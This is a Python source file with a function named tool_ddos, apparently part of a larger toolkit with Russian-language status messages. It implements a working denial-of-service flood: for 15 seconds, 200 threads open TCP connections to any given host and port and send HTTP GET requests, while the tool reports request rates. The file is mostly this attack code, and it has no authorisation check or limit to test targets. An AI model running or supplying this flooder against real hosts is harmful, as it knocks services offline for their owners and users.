# -*- coding: utf-8 -*-
"""Standalone function module: tool_ddos"""
import os, sys, time, math, random, string, json, base64, hashlib, colorsys, codecs
import urllib.parse, urllib.request, urllib.error, webbrowser
import socket, threading, subprocess, ssl, shutil, re, platform, ipaddress
from datetime import datetime, timezone
from collections import Counter
from queue import Queue
from concurrent.futures import ThreadPoolExecutor, as_completed
import pygame
import runtime as rt
from locales import LANGUAGES, UI_TEXT, TOOLS_I18N

def tool_ddos(target_and_port, results):
    (target, port_text) = target_and_port
    mode = 'tcp'
    host = target.strip()
    if '://' in host:
        host = urllib.parse.urlparse(host).hostname or host
    if ':' in host and (not port_text.strip()):
        (h_part, p_part) = host.rsplit(':', 1)
        host = h_part
        port_text = p_part
    try:
        port = int(port_text.strip())
        if not 1 <= port <= 65535:
            raise ValueError
    except ValueError:
        port = 80
        results.append('# порт не указан или некорректен, используется 80')
    results.append(f'[+] DoS генератор: {host}')
    results.append(f'# режим: {mode}  хост: {host}  порт: {port}')
    threads = 200
    duration = 15
    results.append(f'# потоков: {threads}  длительность: {duration}с')
    stats = {'ok': 0, 'err': 0, 'running': True}
    lock = threading.Lock()

    def worker():
        endt = time.time() + duration
        while time.time() < endt and stats['running']:
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(2)
                s.connect((host, port))
                s.sendall(b'GET / HTTP/1.0\r\n\r\n')
                s.close()
                with lock:
                    stats['ok'] += 1
            except Exception:
                with lock:
                    stats['err'] += 1
    ts = []
    for _ in range(threads):
        t = threading.Thread(target=worker, daemon=True)
        t.start()
        ts.append(t)
    start = time.time()
    while time.time() - start < duration:
        time.sleep(1)
        elapsed = time.time() - start
        rps = stats['ok'] / elapsed if elapsed else 0
        rt.state['tool_status'] = f"ok={stats['ok']} err={stats['err']} rps={rps:.0f} t={elapsed:.0f}/{duration}с"
        rt.state['tool_results'] = [f'[+] DoS генератор: {host}', f'# режим: {mode}  хост: {host}  порт: {port}', f'# потоков: {threads}  длительность: {duration}с', f'# прошло: {elapsed:.0f}/{duration}с', f"# успешно: {stats['ok']}  ошибок: {stats['err']}", f'# rps: {rps:.0f}']
    stats['running'] = False
    for t in ts:
        t.join(timeout=2)
    dur = time.time() - start
    results.clear()
    results.append(f'[+] DoS генератор: {host}')
    results.append(f'# режим: {mode}  хост: {host}  порт: {port}')
    results.append(f'# потоков: {threads}  длительность: {duration}с')
    results.append(f'# фактическая длительность: {dur:.1f}с')
    results.append(f"# успешных запросов: {stats['ok']}")
    results.append(f"# ошибок: {stats['err']}")
    results.append(f"# средний rps: {(stats['ok'] / dur if dur else 0):.1f}")
